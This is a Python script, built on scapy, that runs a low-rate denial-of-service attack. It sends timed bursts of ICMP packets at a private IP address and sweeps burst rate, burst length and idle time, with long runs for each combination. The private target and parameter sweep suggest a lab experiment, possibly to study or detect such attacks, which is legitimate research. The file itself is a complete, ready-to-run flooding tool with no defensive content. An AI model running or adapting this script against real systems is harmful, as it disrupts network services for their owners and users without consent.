#!/usr/bin/env python3

from scapy.all import send, IP, ICMP
import time
from itertools import product

# ------------------ Generic LDoS driver (R, L, T) ------------------
def ldos_driver_with_combinations(
    send_func,
    target_ip,
    target_port,   # kept for interface compatibility, not used here
    duration,
    burst_rate_range,
    burst_time_range,
    idle_time_range
):
    for burst_rate, burst_time, idle_time in product(
        burst_rate_range, burst_time_range, idle_time_range
    ):
        print(f"[Net LDoS] R={burst_rate} pkt/s, L={burst_time}s, idle={idle_time}s")
        start_time = time.time()
        while time.time() - start_time < duration:
            burst_start = time.time()
            while time.time() - burst_start < burst_time:
                send_func(target_ip, target_port)
                time.sleep(1 / burst_rate)
            print("[Net LDoS] Silent period")
            time.sleep(idle_time)
        print(f"[Net LDoS] Done with R={burst_rate}, L={burst_time}, T={burst_time + idle_time}")

# ------------------ Network-layer packet (ICMP) ------------------
def send_net_packet(dest_ip, _unused_port):
    icmp_packet = IP(dst=dest_ip) / ICMP() / ("X" * 100)
    send(icmp_packet, verbose=False)

# ------------------ Main ------------------
def main():
    target_ip = "10.0.0.36"
    target_port = 0  # not used for ICMP, but kept for API compatibility

    burst_rate_range = [15, 20, 25, 30, 35, 60, 100]
    burst_time_range = [0.1, 0.2]
    idle_time_range = [1.0, 2.0]
    attack_duration = 5400

    ldos_driver_with_combinations(
        send_net_packet,
        target_ip,
        target_port,
        attack_duration,
        burst_rate_range,
        burst_time_range,
        idle_time_range
    )

if __name__ == "__main__":
    main()

